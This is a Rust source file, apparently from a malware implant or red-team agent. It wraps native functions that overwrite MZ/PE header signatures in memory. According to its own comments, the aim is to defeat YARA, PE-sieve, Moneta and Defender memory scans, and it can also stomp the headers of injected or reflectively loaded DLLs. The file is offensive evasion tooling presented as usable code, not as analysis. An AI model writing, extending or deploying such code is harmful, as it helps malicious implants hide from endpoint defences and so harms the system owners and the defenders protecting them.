#![cfg(target_os = "windows")]
#![allow(dead_code, unused_imports)]
//! # PE Header Stomper — Anti-Memory-Scanner Module
//!
//! Overwrites MZ/PE signature bytes in memory to defeat YARA rules,
//! PE-sieve, and Moneta memory scanners. After the PE is loaded by
//! the Windows loader, these bytes serve no runtime purpose.
//!
//! ## EDR/AV Bypass Impact
//! - **PE-sieve**: Cannot identify unbacked PE images
//! - **YARA**: Rules matching "MZ" or "PE\0\0" miss our image
//! - **Moneta**: Reduced classification confidence
//! - **Defender ATP**: Memory scan for PE artifacts returns empty

use log::{info, warn, error, debug};

// FFI bindings to native C implementation
extern "C" {
    fn stomp_pe_header_self() -> i32;
    fn stomp_pe_header_module(module_base: *mut std::ffi::c_void) -> i32;
    fn is_header_stomped() -> i32;
}

/// Result of a PE header stomp operation
#[derive(Debug, Clone)]
pub struct StompResult {
    pub success: bool,
    pub target: String,
    pub error: Option<String>,
}

/// Stomp the PE header of the current process image.
/// Should be called early in agent initialization, after all
/// imports have been resolved.
pub fn stomp_self() -> StompResult {
    #[cfg(target_os = "windows")]
    {
        let result = unsafe { stomp_pe_header_self() };
        match result {
            0 => {
                info!("[HeaderStomp]  Self PE header stomped — MZ/PE signatures destroyed");
                StompResult { success: true, target: "self".into(), error: None }
            }
            -1 => {
                warn!("[HeaderStomp]  Failed to get module base");
                StompResult { success: false, target: "self".into(),
                    error: Some("GetModuleHandle failed".into()) }
            }
            -2 => {
                warn!("[HeaderStomp]  Failed to change memory protection");
                StompResult { success: false, target: "self".into(),
                    error: Some("VirtualProtect/NtProtect failed".into()) }
            }
            -3 => {
                warn!("[HeaderStomp]  Invalid PE structure");
                StompResult { success: false, target: "self".into(),
                    error: Some("Not a valid PE image".into()) }
            }
            code => {
                warn!("[HeaderStomp]  Unknown error: {}", code);
                StompResult { success: false, target: "self".into(),
                    error: Some(format!("Unknown error code: {}", code)) }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        StompResult { success: false, target: "self".into(),
            error: Some("PE header stomping only available on Windows".into()) }
    }
}

/// Stomp the PE header of an arbitrary loaded module.
/// Useful for stomping injected DLLs or reflectively loaded PEs.
pub fn stomp_module(base: *mut std::ffi::c_void) -> StompResult {
    #[cfg(target_os = "windows")]
    {
        let result = unsafe { stomp_pe_header_module(base) };
        let target = format!("module@{:p}", base);
        match result {
            0 => {
                info!("[HeaderStomp]  Module PE header stomped at {:p}", base);
                StompResult { success: true, target, error: None }
            }
            code => {
                warn!("[HeaderStomp]  Module stomp failed: {}", code);
                StompResult { success: false, target,
                    error: Some(format!("Error code: {}", code)) }
            }
        }
    }

    #[cfg(not(target_os = "windows"))]
    {
        let _ = base;
        StompResult { success: false, target: "module".into(),
            error: Some("Windows only".into()) }
    }
}

/// Check if our own PE header has already been stomped.
pub fn is_stomped() -> bool {
    #[cfg(target_os = "windows")]
    { unsafe { is_header_stomped() != 0 } }

    #[cfg(not(target_os = "windows"))]
    { false }
}
